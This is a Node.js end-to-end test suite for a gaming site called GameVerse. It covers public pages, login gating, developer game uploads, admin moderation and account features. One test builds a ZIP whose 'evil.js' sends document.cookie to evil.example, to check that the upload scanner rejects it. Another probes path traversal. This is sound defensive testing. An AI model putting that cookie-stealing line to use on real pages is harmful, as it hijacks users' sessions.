/* GameVerse end-to-end suite (owner rule: browsing public, playing/downloading gated).
   Common: all content pages + APIs. Anon extras: play gate panel, 401 on download log.
   Authed extras (TEST_COOKIE=gv_session=…): engines serve canvas, profile opens.
   usage: node tests/run.mjs <base-url> */
const BASE = (process.argv[2] || process.env.TEST_URL || '').replace(/\/$/, '');
if (!BASE) { console.error('usage: node tests/run.mjs <base-url>'); process.exit(1); }
const COOKIE = process.env.TEST_COOKIE ?? '';
const AUTHED = COOKIE !== '';
let pass = 0, fail = 0;
const ok = (name, cond) => { if (cond) { pass++; console.log('PASS', name); } else { fail++; console.log('FAIL', name); } };

async function get(path, extraHeaders = {}) {
  const headers = { ...extraHeaders };
  if (COOKIE) headers.Cookie = headers.Cookie ? `${COOKIE}; ${headers.Cookie}` : COOKIE;
  const r = await fetch(BASE + path, { redirect: 'manual', headers });
  return { status: r.status, text: await r.text(), headers: r.headers };
}
async function post(path, body, extraHeaders = {}) {
  const headers = { 'Content-Type': 'application/json', ...extraHeaders };
  if (COOKIE) headers.Cookie = COOKIE;
  const r = await fetch(BASE + path, { method: 'POST', headers, body: JSON.stringify(body) });
  return { status: r.status, text: await r.text() };
}

/* ---------- entry & public surface ---------- */
const login = await get('/login');
if (AUTHED) ok('login redirects signed-in users home', login.status === 307);
else {
  ok('login gate 200 with email-only panel', login.status === 200 && login.text.includes('data-testid="login-gate"') && login.text.includes('data-testid="email-only-gate"'));
  ok('login gate mentions Brevo, no Google/phone', login.text.includes('Brevo') && !login.text.includes('Continue with Google') && !login.text.includes('Send SMS code'));
  const arLogin = await get('/login', { Cookie: 'gv_lang=ar' });
  ok('arabic rtl login', arLogin.text.includes('dir="rtl"') && arLogin.text.includes('lang="ar"'));
}
for (const p of ['/privacy', '/terms', '/copyright', '/partners', '/support']) ok(`public ${p}`, (await get(p)).status === 200);
ok('ads.txt live with publisher', (await get('/ads.txt')).text.includes('pub-6858364141205978'));
ok('axiom verification meta on home (R123)', (await get('/')).text.includes('axiom-verify-sjhMX4m7X6hvS47ySkniHkVo'));
ok('robots blocks admin', (await get('/robots.txt')).text.includes('/admin'));
const sitemap = await get('/sitemap.xml');
ok('sitemap includes game pages', sitemap.status === 200 && sitemap.text.includes('/games/mindustry'));
const cap = await get('/api/captcha');
const capJ = JSON.parse(cap.text);
ok('captcha endpoint serves svg challenge', cap.status === 200 && capJ.id && capJ.svg.includes('<svg'));
ok('support validates input', (await post('/api/support', { name: 'A', email: 'not-an-email', message: 'short' })).status === 400);
ok('google oauth disabled (410)', (await post('/api/auth/session', { idToken: 'x'.repeat(20) })).status === 410);
ok('email otp requires captcha', (await post('/api/auth/email', { step: 'request', email: 'someone@gmail.com' })).status === 400);
ok('registration is gmail-only', (await post('/api/auth/email', { step: 'request', email: 'player@example.com', captchaId: capJ.id, captchaAnswer: capJ.answer })).status === 400);
ok('email otp wrong code rejected', [401, 429].includes((await post('/api/auth/email', { step: 'verify', email: 'player@gmail.com', code: '000000' })).status));
ok('admin stats requires auth', [401, 403, 307].includes((await get('/api/admin/stats')).status));

/* ---------- public browsing ---------- */
const home = await get('/');
ok('home 200 public', home.status === 200);
ok('home brand + seeded game', home.text.includes('GameVerse') && home.text.includes('Mindustry'));
ok('home real stats line', home.text.includes('data-testid="real-stats"'));
ok('home mockup panels', home.text.includes('data-testid="home-panels"'));
ok('home community banner', home.text.includes('data-testid="community-banner"'));
ok('home hero carousel (mockup)', home.text.includes('data-testid="hero-carousel"'));
ok('home three library rows', home.text.includes('(Play Online)') && home.text.includes('(Download)') && home.text.includes('(Original Games)'));
ok('footer four columns', home.text.includes('Quick links') && home.text.includes('Legal'));
ok('game cards carry real art', home.text.includes('/covers/memory-grid.png') && home.text.includes('/covers/mindustry.jpg'));
ok('real adsense unit wired (owner slot)', home.text.includes('adsbygoogle') && home.text.includes('6130970010') && home.text.includes('ca-pub-6858364141205978'));
ok('footer telegram channel with icon', home.text.includes('t.me/GameVerseGames') && home.text.includes('GameVerse | Play More'));

const games = await get('/games');
ok('library 200', games.status === 200);
ok('search finds Mindustry', (await get('/games?q=mindustry')).text.includes('Mindustry'));
ok('empty search state', (await get('/games?q=zzzqqxx')).text.includes('data-testid="empty-results"'));
ok('original cover art served', ((await get('/covers/memory-grid.png')).headers.get('content-type') ?? '').includes('image/'));
const sidebar = await get('/games?type=play');
ok('library sidebar layout', sidebar.status === 200 && sidebar.text.includes('data-testid="games-sidebar"'));
ok('library live/download split', sidebar.text.includes('Live Play Games') || sidebar.text.includes('الألعاب المباشرة'));
ok('category filter racing', (await get('/games?category=racing')).text.includes('SuperTuxKart') && (await get('/games?category=racing')).text.includes('Neon Lane'));
ok('action category filter', (await get('/games?category=action')).text.includes('GTA'));
ok('sandbox category filter', (await get('/games?category=sandbox')).text.includes('Minecraft'));

const gp = await get('/games/mindustry');
ok('game page 200', gp.status === 200);
ok('game page JSON-LD VideoGame', gp.text.includes('application/ld+json') && gp.text.includes('VideoGame'));
ok('game page license real', gp.text.includes('GPL-3.0'));
ok('game page canonical', gp.text.includes('rel="canonical"'));
ok('game page mockup tabs', gp.text.includes('data-testid="game-tabs"'));
ok('gta official-store page', (await get('/games/gta-san-andreas')).text.includes('Commercial — official store only'));

const dl = await get('/downloads');
ok('downloads 200 public', dl.status === 200);
ok('downloads real version', dl.text.includes('v160.7'));
ok('downloads link status badge', dl.text.includes('Link verified'));
ok('downloads grid layout', dl.text.includes('data-testid="downloads-grid"'));
ok('new oss games in downloads', dl.text.includes('Warzone 2100') && dl.text.includes('OpenRA'));
const lbPage = await get('/leaderboards');
ok('leaderboards page live', lbPage.status===200 && lbPage.text.includes('Shadow Dash'));
const lbApi = await get('/api/leaderboard?slug=shadow-dash');
ok('leaderboard api json', lbApi.status===200 && lbApi.text.includes('allTime'));
const pvRes = await post('/api/pageview', { path: '/qa-traffic' });
ok('pageview beacon accepted', pvRes.status===200);
const gpPage = await get('/games/shadow-dash');
ok('og image + share links', gpPage.text.includes('og:image') && gpPage.text.includes('wa.me') && gpPage.text.includes('twitter.com/intent') && gpPage.text.includes('t.me/share'));
ok('consent mode bootstrap', gpPage.text.includes("gtag('consent','default'"));
ok('hreflang alternates', gpPage.text.includes('hrefLang'));
const privPage = await get('/privacy');
ok('privacy mentions consent', privPage.status===200 && /consent/i.test(privPage.text));
ok('pixel wheels win+android real artifacts', dl.text.includes('Pixel Wheels') && dl.text.includes('Android (apk)') && dl.text.includes('Windows 64 (zip)'));
ok('brand-new oss games in downloads', dl.text.includes('osu!') && dl.text.includes('DevilutionX') && dl.text.includes('Cataclysm') && dl.text.includes('Open Surge'));
for (const [slug,title] of [['osu-lazer','osu!'],['devilutionx','DevilutionX'],['cataclysm-dda','Cataclysm'],['open-surge','Open Surge']]) {
  const g = await get('/games/'+slug);
  ok('new game page '+slug, g.status===200 && g.text.includes(title));
}
ok('unciv refreshed to 4.22.13', dl.text.includes('4.22.13'));
ok('direct artifact buttons present', dl.text.includes('Windows 64 (zip)') && dl.text.includes('Windows 64 installer (exe)'));

const origPage = await get('/original-games');
ok('originals 200 + legacy titles', origPage.status === 200 && ['Memory Grid', 'NumFuse', 'Pixel Trail', 'Neon Lane'].every((t) => origPage.text.includes(t)));
ok('originals featured banner', origPage.text.includes('data-testid="originals-featured"'));
ok('originals library lists the trio', origPage.text.includes('Shadow Dash') && origPage.text.includes('Jewel Quest') && origPage.text.includes('Nitro Street'));
for (const slug of ['shadow-dash', 'jewel-quest', 'nitro-street']) {
  const pg = await get(`/games/${slug}`);
  ok(`${slug} page 200 + studio credit`, pg.status === 200 && pg.text.includes('Ahmed Becetti'));
}
ok('trio cover art served', ((await get('/covers/shadow-dash.jpg')).headers.get('content-type') ?? '').includes('image/'));
ok('categories neon tiles', (await get('/categories')).text.includes('data-testid="category-tiles"'));
ok('search results rows', (await get('/search?q=mindustry')).text.includes('data-testid="results-count"'));
ok('support help center + form', (await get('/support')).text.includes('data-testid="support-form"'));
ok('news feed carries real studio events', (await get('/news')).text.includes('Partnership applications submitted'));
ok('copyright policy page', (await get('/copyright')).text.includes('Third-party games'));

/* ---------- gated actions ---------- */
const play = await get('/play/memory-grid');
if (AUTHED) {
  ok('play serves engine when signed in', play.status === 200 && play.text.includes('data-engine="memory-grid"'));
} else {
  ok('play gated for anon (email gate, no engine)', play.status === 200 && play.text.includes('data-testid="play-gate"') && !play.text.includes('data-engine="memory-grid"'));
}
ok('play page info + controls panels', play.text.includes('Game info') && play.text.includes('Controls'));
ok('download-only game has no play page', (await get('/play/mindustry')).status === 404);
const dlLog = await post('/api/downloads', { slug: 'mindustry' });
if (AUTHED) ok('download log recorded signed in', [200, 400].includes(dlLog.status));
else ok('downloads require sign-in', dlLog.status === 401);
const fav = await post('/api/favorites', { gameId: 1 });
if (!AUTHED) ok('favorites require sign-in', fav.status === 401);
const prof = await get('/profile');
if (AUTHED) ok('profile sidebar account screen', prof.status === 200 && prof.text.includes('data-testid="profile-side"'));
else ok('profile redirects anon to login', prof.status === 307);
for (const slug of ['shadow-dash', 'jewel-quest', 'nitro-street']) {
  const pl = await get(`/play/${slug}`);
  if (AUTHED) ok(`${slug} play serves engine`, pl.status === 200 && pl.text.includes(`data-engine="${slug}"`));
  else ok(`${slug} play gated for anon`, pl.status === 200 && pl.text.includes('data-testid="play-gate"') && !pl.text.includes(`data-engine="${slug}"`));
}

/* ---------- R103: full platform expansion (spec) ---------- */
const devsPage = await get('/developers');
ok('developers portal page live', devsPage.status === 200 && devsPage.text.includes('data-testid="dev-portal-title"'));
const chPage = await get('/challenges');
ok('daily challenges page live', chPage.status === 200 && chPage.text.includes('data-testid="challenge-today"'));
ok('challenges countdown widget', chPage.text.includes('data-testid="challenge-countdown"'));
const aboutPage = await get('/about');
ok('about page live with real facts', aboutPage.status === 200 && aboutPage.text.includes('Ahmed Becetti'));
const partnersPage2 = await get('/partners');
ok('partnership inquiry form live', partnersPage2.text.includes('data-testid="partnership-form"'));
ok('outreach targets + honest disclaimer', partnersPage2.text.includes('playtouch.net') && partnersPage2.text.includes('developer.nintendo.com/contact') && partnersPage2.text.includes('not confirmed GameVerse partners'));
ok('home daily challenge + dev panels', home.text.includes('data-testid="challenge-panel"') && home.text.includes('data-testid="dev-panel"'));
ok('nav carries challenges + developers', home.text.includes('href="/challenges"') && home.text.includes('href="/developers"'));
if (!AUTHED) {
  ok('dev dashboard gated for anon', (await get('/dev')).status === 307);
  ok('dev api requires auth', (await get('/api/dev/studio')).status === 401);
}
const origApi = await get('/api/games?original=1&limit=48');
const origJson = JSON.parse(origApi.text);
ok('api originals filter is real', origApi.status === 200 && origJson.games.length > 0 && origJson.games.every((g) => g.engine));
ok('search filters UI live', (await get('/search?original=1')).text.includes('data-testid="search-filters"'));
ok('breadcrumbs on game page', gpPage.text.includes('data-testid="breadcrumbs"') && gpPage.text.includes('BreadcrumbList'));
ok('partnership inquiry validates input', (await post('/api/partnerships', { company: 'X', email: 'bad', kind: 'html5-games', message: 'short' })).status === 400);

/* ---------- R103 E2E: real developer account + sample game (spec mandatory feature) ---------- */
const DEV_COOKIE = process.env.TEST_COOKIE_DEV ?? '';
const ADMIN_COOKIE = process.env.TEST_COOKIE_ADMIN ?? '';
const DEL_COOKIE = process.env.TEST_COOKIE_DEL ?? '';
const SESS_COOKIE = process.env.TEST_COOKIE_SESS ?? '';
if (AUTHED && DEV_COOKIE && ADMIN_COOKIE) {
  const asReq = async (cookie, path, init = {}) => {
    const r = await fetch(BASE + path, { redirect: 'manual', ...init, headers: { ...(cookie ? { Cookie: cookie } : {}), ...(init.headers || {}) } });
    const text = await r.text();
    let json = null; try { json = JSON.parse(text); } catch {}
    return { status: r.status, text, json, headers: r.headers };
  };

  /* minimal real ZIP writer (stored entries) — builds genuine archives for upload */
  function crc32(buf) {
    if (!crc32.t) { crc32.t = []; for (let n = 0; n < 256; n++) { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; crc32.t[n] = c >>> 0; } }
    let crc = 0xffffffff;
    for (const b of buf) crc = crc32.t[(crc ^ b) & 0xff] ^ (crc >>> 8);
    return (crc ^ 0xffffffff) >>> 0;
  }
  function makeZip(files) {
    const locals = [], cds = []; let offset = 0;
    for (const f of files) {
      const nameBuf = Buffer.from(f.name); const crc = crc32(f.data);
      const lh = Buffer.alloc(30);
      lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt16LE(20, 6);
      lh.writeUInt32LE(crc, 14); lh.writeUInt32LE(f.data.length, 18); lh.writeUInt32LE(f.data.length, 22);
      lh.writeUInt16LE(nameBuf.length, 26);
      locals.push(lh, nameBuf, f.data);
      const cd = Buffer.alloc(46);
      cd.writeUInt32LE(0x02014b50, 0); cd.writeUInt16LE(20, 4); cd.writeUInt16LE(20, 6);
      cd.writeUInt32LE(crc, 16); cd.writeUInt32LE(f.data.length, 20); cd.writeUInt32LE(f.data.length, 24);
      cd.writeUInt16LE(nameBuf.length, 28); cd.writeUInt32LE(offset, 42);
      cds.push(cd, nameBuf);
      offset += 30 + nameBuf.length + f.data.length;
    }
    const cdBuf = Buffer.concat(cds);
    const eocd = Buffer.alloc(22);
    eocd.writeUInt32LE(0x06054b50, 0); eocd.writeUInt16LE(files.length, 8); eocd.writeUInt16LE(files.length, 10);
    eocd.writeUInt32LE(cdBuf.length, 12); eocd.writeUInt32LE(offset, 16);
    return Buffer.concat([...locals, cdBuf, eocd]);
  }
  const uploadZip = async (id, zipBuf, name) => {
    const fd = new FormData();
    fd.append('file', new Blob([new Uint8Array(zipBuf)], { type: 'application/zip' }), name);
    return asReq(DEV_COOKIE, `/api/dev/submissions/${id}/build`, { method: 'POST', body: fd });
  };

  const studio0 = await asReq(DEV_COOKIE, '/api/dev/studio');
  ok('dev: studio endpoint opens for signed-in user', studio0.status === 200);
  const saveStudio = await asReq(DEV_COOKIE, '/api/dev/studio', { method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ studioName: 'QA Portal Studio', contactEmail: 'qadevportal@gmail.com', website: 'https://example.com', bio: 'QA studio for portal E2E.' }) });
  ok('dev: studio profile saved', saveStudio.status === 200 && saveStudio.json.ok);

  const createSub = await asReq(DEV_COOKIE, '/api/dev/submissions', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ title: 'QA Portal Game', description: 'A tiny sample game submitted through the developer portal E2E test.', instructions: 'Click the button to score points.', ownership: 'I created this sample game for QA and own all rights to it.', devices: ['desktop', 'mobile'], categorySlug: '' }) });
  ok('dev: draft submission created', createSub.status === 201 && createSub.json.id > 0);
  const subId = createSub.json.id;

  const evilZip = makeZip([
    { name: 'index.html', data: Buffer.from('<html><body>evil</body></html>') },
    { name: 'evil.js', data: Buffer.from('const s = document.cookie; fetch("https://evil.example/?c=" + s);') }
  ]);
  const evilRes = await uploadZip(subId, evilZip, 'evil.zip');
  ok('security: build touching cookies rejected', evilRes.status === 422 && evilRes.json.report.verdict === 'fail');

  const exeZip = makeZip([
    { name: 'index.html', data: Buffer.from('<html><body>game</body></html>') },
    { name: 'installer.exe', data: Buffer.from('MZfakeexe') }
  ]);
  ok('security: executable rejected', (await uploadZip(subId, exeZip, 'exe.zip')).status === 422);

  const goodZip = makeZip([
    { name: 'index.html', data: Buffer.from('<!doctype html><html><head><title>QA PORTAL GAME</title><link rel="stylesheet" href="style.css"></head><body><h1>QA PORTAL GAME</h1><button id="b">Score</button><p id="s">0</p><script src="game.js"></script></body></html>') },
    { name: 'style.css', data: Buffer.from('body{background:#111;color:#fff;font-family:sans-serif}') },
    { name: 'game.js', data: Buffer.from('let n=0;document.getElementById("b").onclick=()=>{n++;document.getElementById("s").textContent=n;};') }
  ]);
  const goodRes = await uploadZip(subId, goodZip, 'qa-game.zip');
  ok('dev: valid build accepted with pass report', goodRes.status === 200 && goodRes.json.report.verdict === 'pass' && goodRes.json.report.files === 3);

  const png1x1 = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', 'base64');
  const fdImg = new FormData();
  fdImg.append('file', new Blob([new Uint8Array(png1x1)], { type: 'image/png' }), 'cover.png');
  const shotRes = await asReq(DEV_COOKIE, `/api/dev/submissions/${subId}/screenshot`, { method: 'POST', body: fdImg });
  ok('dev: cover screenshot stored', shotRes.status === 200 && shotRes.json.ok);

  const submitRes = await asReq(DEV_COOKIE, `/api/dev/submissions/${subId}/submit`, { method: 'POST' });
  ok('dev: submitted for review', submitRes.status === 200 && submitRes.json.status === 'submitted');

  const queue = await asReq(ADMIN_COOKIE, '/api/admin/submissions');
  ok('admin: submission in review queue', queue.status === 200 && queue.json.submissions.some((s) => s.id === subId && s.status === 'submitted'));
  const act = (action, notes) => asReq(ADMIN_COOKIE, '/api/admin/submissions', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ submissionId: subId, action, notes: notes ?? '' }) });
  ok('admin: open review', (await act('open')).status === 200);
  ok('admin: reject requires notes', (await act('reject')).status === 400);
  ok('admin: approve', (await act('approve')).status === 200);
  const publishRes = await act('publish');
  ok('admin: publish creates real catalog game', publishRes.status === 200 && publishRes.json.slug);
  const devSlug = publishRes.json.slug;

  const pubPage = await get(`/games/${devSlug}`);
  ok('published game page live for everyone', pubPage.status === 200 && pubPage.text.includes('QA Portal Game') && pubPage.text.includes('QA Portal Studio'));
  const pubPlay = await get(`/play/${devSlug}`);
  ok('published game playable via sandbox route', pubPlay.status === 200 && pubPlay.text.includes('/api/dev-build/'));
  const built = await get(`/api/dev-build/${subId}/index.html`);
  ok('build served with opaque-origin sandbox CSP', built.status === 200 && (built.headers.get('content-security-policy') || '').includes('sandbox') && built.text.includes('QA PORTAL GAME'));
  ok('build assets served', (await get(`/api/dev-build/${subId}/game.js`)).status === 200);
  ok('build path traversal blocked', [400, 404].includes((await get(`/api/dev-build/${subId}/..%2F..%2Fetc`)).status));

  const statsRes = await asReq(DEV_COOKIE, `/api/dev/submissions/${subId}/stats`);
  ok('dev: real stats + honest revenue-share status', statsRes.status === 200 && statsRes.json.stats && statsRes.json.revenueShare.active === false);

  const playRes = await asReq(DEV_COOKIE, '/api/play-sessions', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ slug: devSlug, score: 1200, durationSec: 20 }) });
  ok('dev: play session recorded on community game', playRes.status === 200);
  const profRes = await asReq(DEV_COOKIE, '/api/profile');
  const badgeKeys = (profRes.json.achievements || []).map((a) => a.key);
  ok('achievements awarded from real play', badgeKeys.includes('first-play') && badgeKeys.includes('scorer-1k'));
  const devProf2 = await asReq(DEV_COOKIE, '/api/profile');
  const devBoard = await get(`/api/leaderboard?slug=${devSlug}`);
  ok('community game joins leaderboards', devBoard.status === 200 && devBoard.text.includes(devProf2.json.user.username));
  const profilePage2 = await asReq(DEV_COOKIE, '/profile');
  ok('profile shows achievements section', profilePage2.status === 200 && profilePage2.text.includes('data-testid="achievements"') && profilePage2.text.includes('badge-first-play'));

  const inqRes = await asReq('', '/api/partnerships', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ company: 'QA Partner Co', email: `qa-partner-${Date.now()}@gameverse.local`, website: 'https://qa-partner.example', kind: 'html5-games', message: 'End-to-end test of the partnership inquiry form with a realistic message.' }) });
  ok('partnership inquiry delivered', inqRes.status === 200 && inqRes.json.id > 0);
  const inqList = await asReq(ADMIN_COOKIE, '/api/admin/partnerships');
  ok('admin: inquiry in pipeline', inqList.status === 200 && inqList.json.inquiries.some((i) => i.company === 'QA Partner Co'));
  const inqPatch = await asReq(ADMIN_COOKIE, '/api/admin/partnerships', { method: 'PATCH', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ id: inqRes.json.id, status: 'contacted' }) });
  ok('admin: inquiry status updated', inqPatch.status === 200);

  ok('admin: suspend hides the game', (await act('suspend')).status === 200 && (await get(`/play/${devSlug}`)).status === 404);
  ok('admin: resume restores the game', (await act('resume')).status === 200 && (await get(`/play/${devSlug}`)).status === 200);
  const eventsRes = await asReq(ADMIN_COOKIE, '/api/admin/events');
  ok('admin: system events audited', eventsRes.status === 200 && eventsRes.json.events.some((e) => e.kind === 'dev_published'));
  ok('admin: remove deletes game + submission', (await act('remove')).status === 200 && (await get(`/games/${devSlug}`)).status === 404);
  const afterRemove = await asReq(DEV_COOKIE, '/api/dev/submissions');
  ok('dev: removed submission gone from dashboard', afterRemove.status === 200 && !afterRemove.json.submissions.some((s) => s.id === subId));
} else if (AUTHED) {
  console.log('SKIP R103 dev-portal E2E (set TEST_COOKIE_DEV and TEST_COOKIE_ADMIN)');
}

/* ---------- R104: bundle B locales + C4 public profiles ---------- */
for (const [code, needle] of [['es', 'Inicio'], ['pt-BR', 'Início'], ['tr', 'Ana sayfa'], ['id', 'Beranda']]) {
  const lp = await get(`/?lang=${code}`);
  ok(`locale ${code} renders localized nav`, lp.status === 200 && lp.text.includes(needle));
}
const esGame = await get('/games/shadow-dash?lang=es');
ok('game description localized (es)', esGame.status === 200 && esGame.text.includes('Corre, salta y atraviesa'));
ok('hreflang carries all bundle-B locales', esGame.text.includes('?lang=es') && esGame.text.includes('?lang=pt-BR') && esGame.text.includes('?lang=tr') && esGame.text.includes('?lang=id'));
ok('unknown player profile 404s', (await get('/players/definitely-not-a-player-xyz')).status === 404);

if (AUTHED) {
  const meJ = JSON.parse((await get('/api/profile')).text);
  ok('profile api exposes profilePublic flag', meJ.user && typeof meJ.user.profilePublic === 'boolean');
  const myName = meJ.user.username;
  await post('/api/play-sessions', { slug: 'shadow-dash', score: 9999999, durationSec: 10 });
  let lbHtml = await get('/leaderboards');
  for (let i = 0; i < 6 && !lbHtml.text.includes(`/players/${encodeURIComponent(myName)}`); i++) {
    await new Promise((r) => setTimeout(r, 800)); // Neon replica lag on first-ever play
    lbHtml = await get('/leaderboards');
  }
  ok('leaderboard links to public profiles', lbHtml.text.includes(`/players/${encodeURIComponent(myName)}`));
  const pubOn = await fetch(BASE + '/api/profile', { method: 'PATCH', headers: { 'Content-Type': 'application/json', Cookie: COOKIE }, body: JSON.stringify({ profilePublic: true }) });
  ok('profile PATCH accepts privacy setting', pubOn.status === 200);
  const pubPage = await get(`/players/${encodeURIComponent(myName)}`);
  ok('public profile renders with real stats', pubPage.status === 200 && pubPage.text.includes('data-testid="player-profile"') && pubPage.text.includes('Shadow Dash'));
  const priv = await fetch(BASE + '/api/profile', { method: 'PATCH', headers: { 'Content-Type': 'application/json', Cookie: COOKIE }, body: JSON.stringify({ profilePublic: false }) });
  ok('profile can go private', priv.status === 200 && (await get(`/players/${encodeURIComponent(myName)}`)).status === 404);
  await fetch(BASE + '/api/profile', { method: 'PATCH', headers: { 'Content-Type': 'application/json', Cookie: COOKIE }, body: JSON.stringify({ profilePublic: true }) });
  const profHtml = await get('/profile');
  ok('profile settings show public toggle', profHtml.status === 200 && profHtml.text.includes('data-testid="profile-public-toggle"'));
}


/* ---------- R105: bundle D (legal AR/EN, press kit, self-service deletion) ---------- */
const press = await get('/press');
ok('press kit live with real counts', press.status === 200 && press.text.includes('data-testid="press-kit"') && /published games across/.test(press.text));
ok('footer exposes press kit link', (await get('/')).text.includes('href="/press"'));
ok('privacy has Arabic official version', (await get('/privacy?lang=ar')).text.includes('سياسة الخصوصية'));
ok('terms has Arabic official version', (await get('/terms?lang=ar')).text.includes('شروط الاستخدام'));
ok('non-official locale shows legal notice', (await get('/privacy?lang=es')).text.includes('Versiones oficiales'));
ok('sitemap lists press kit', (await get('/sitemap.xml')).text.includes('/press'));

if (AUTHED) {
  const profHtml5 = await get('/profile');
  ok('settings expose account deletion', profHtml5.status === 200 && profHtml5.text.includes('data-testid="delete-account"'));
  if (DEL_COOKIE) {
    const req5 = async (init = {}) => { const r = await fetch(BASE + '/api/profile', { ...init, headers: { Cookie: DEL_COOKIE, ...(init.headers || {}) } }); return { status: r.status, json: await r.json().catch(() => null) }; };
    const d0 = await req5();
    const d1 = await req5({ method: 'DELETE' });
    const d2 = await req5();
    const d3 = await req5({ method: 'DELETE' });
    ok('self-service account deletion cascades', d0.status === 200 && d0.json?.user && d1.status === 200 && d2.status === 200 && d2.json?.user === null && d3.status === 401);
  } else console.log('SKIP deletion (no DEL cookie)');
}


/* ---------- R106: first-party admin analytics + honest public status ---------- */
const statusPg = await get('/status');
ok('public status page measures live checks', statusPg.status === 200 && statusPg.text.includes('data-testid="status-page"') && /ms|—/.test(statusPg.text));
ok('footer exposes status page', (await get('/')).text.includes('href="/status"'));
ok('sitemap lists status page', (await get('/sitemap.xml')).text.includes('/status'));
ok('admin analytics hidden from guests', !(await get('/admin/analytics')).text.includes('data-testid="admin-analytics"'));

if (AUTHED) {
  ok('admin analytics hidden from non-admin players', !(await get('/admin/analytics')).text.includes('data-testid="admin-analytics"'));
}
if (ADMIN_COOKIE) {
  const admReq = async (path) => { const r = await fetch(BASE + path, { headers: { Cookie: ADMIN_COOKIE } }); return { status: r.status, text: await r.text() }; };
  await fetch(BASE + '/api/pageview', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ path: '/qa-analytics-probe' }) });
  const an = await admReq('/admin/analytics');
  ok('admin analytics renders live first-party traffic', an.status === 200 && an.text.includes('data-testid="admin-analytics"') && an.text.includes('admin-analytics-recent') && an.text.includes('/qa-analytics-probe'));
  const dash = await admReq('/admin');
  ok('admin dashboard links to analytics', dash.text.includes('data-testid="admin-analytics-link"'));
}


/* ---------- R107: opt-in weekly digest (Brevo) ---------- */
ok('digest preview requires sign-in', (await fetch(BASE + '/api/digest/preview', { method: 'POST' })).status === 401);
ok('digest run requires admin', (await fetch(BASE + '/api/admin/digest', { method: 'POST' })).status === 403);

if (AUTHED) {
  const p1 = await fetch(BASE + '/api/profile', { method: 'PATCH', headers: { 'Content-Type': 'application/json', Cookie: COOKIE }, body: JSON.stringify({ digestOptIn: true }) });
  const p2r = await fetch(BASE + '/api/profile', { headers: { Cookie: COOKIE } });
  const p2 = JSON.parse(await p2r.text());
  ok('digest opt-in persists on profile', p1.status === 200 && p2.user.digestOptIn === true);
  const prof7 = await get('/profile');
  ok('settings show digest switch + preview', prof7.text.includes('data-testid="digest-toggle"') && prof7.text.includes('data-testid="digest-preview-btn"'));
  const pv = await fetch(BASE + '/api/digest/preview', { method: 'POST', headers: { Cookie: COOKIE } });
  const pvj = await pv.json().catch(() => ({}));
  ok('digest preview sends (or logs failure) honestly', (pv.status === 200 && typeof pvj.delivered === 'boolean') || pv.status === 429);
  const pv2 = await fetch(BASE + '/api/digest/preview', { method: 'POST', headers: { Cookie: COOKIE } });
  ok('digest preview rate-limited to 1/hour', pv2.status === 429);
}
if (ADMIN_COOKIE) {
  const run7 = await fetch(BASE + '/api/admin/digest', { method: 'POST', headers: { Cookie: ADMIN_COOKIE } });
  const rj = await run7.json().catch(() => ({}));
  ok('admin digest run reports honest counts', run7.status === 200 && rj.optedIn >= 1 && rj.sent + rj.failed === rj.due);
  const dash7 = await fetch(BASE + '/admin', { headers: { Cookie: ADMIN_COOKIE } });
  ok('admin dashboard shows digest panel', (await dash7.text()).includes('data-testid="admin-digest-panel"'));
}


/* ---------- R108: GDPR export + cron-guarded weekly digest ---------- */
ok('data export requires sign-in', (await fetch(BASE + '/api/profile/export')).status === 401);
ok('cron digest rejects missing secret', (await fetch(BASE + '/api/cron/digest')).status === 401);
ok('cron digest rejects wrong secret', (await fetch(BASE + '/api/cron/digest', { headers: { Authorization: 'Bearer wrong-secret' } })).status === 401);

if (AUTHED) {
  const ex = await fetch(BASE + '/api/profile/export', { headers: { Cookie: COOKIE } });
  const exj = JSON.parse(await ex.text());
  const meJ8 = JSON.parse((await get('/api/profile')).text);
  ok('data export returns complete personal JSON', ex.status === 200 && exj.platform === 'GameVerse' && exj.profile && exj.profile.username === meJ8.user.username && Array.isArray(exj.playSessions) && typeof exj.exportedAt === 'string');
  ok('settings expose export button', (await get('/profile')).text.includes('data-testid="export-data-btn"'));
}


/* ---------- R109: active session management ---------- */
ok('sessions list requires sign-in', (await fetch(BASE + '/api/sessions')).status === 401);

if (AUTHED) {
  const s1 = await fetch(BASE + '/api/sessions', { headers: { Cookie: COOKIE } });
  const s1j = await s1.json();
  ok('sessions list flags exactly one current', s1.status === 200 && Array.isArray(s1j.sessions) && s1j.sessions.length >= 1 && s1j.sessions.filter((x) => x.current).length === 1);
  const ro = await fetch(BASE + '/api/sessions/revoke-others', { method: 'POST', headers: { Cookie: COOKIE } });
  const s2 = await (await fetch(BASE + '/api/sessions', { headers: { Cookie: COOKIE } })).json();
  ok('revoke-others keeps only current device', ro.status === 200 && s2.sessions.length === 1 && s2.sessions[0].current === true && (await get('/api/profile')).status === 200);
  ok('profile shows sessions panel', (await get('/profile')).text.includes('data-testid="sessions-panel"'));
}
if (SESS_COOKIE) {
  const sl = await (await fetch(BASE + '/api/sessions', { headers: { Cookie: SESS_COOKIE } })).json();
  const mine = (sl.sessions || []).find((x) => x.current);
  const rv = await fetch(BASE + '/api/sessions/revoke', { method: 'POST', headers: { 'Content-Type': 'application/json', Cookie: SESS_COOKIE }, body: JSON.stringify({ id: mine?.id }) });
  const after = await fetch(BASE + '/api/profile', { headers: { Cookie: SESS_COOKIE } });
  ok('revoking my current session kills the cookie', !!mine && rv.status === 200 && after.status === 401 || after.status === 200 && JSON.parse(await after.clone().text())?.user === null);
}


/* ---------- R110: new originals orbit-catch + brick-storm ---------- */
for (const [slug, title] of [['orbit-catch', 'Orbit Catch'], ['brick-storm', 'Brick Storm']]) {
  const gp = await get(`/games/${slug}`);
  ok(`new original ${slug} page live`, gp.status === 200 && gp.text.includes(title));
}
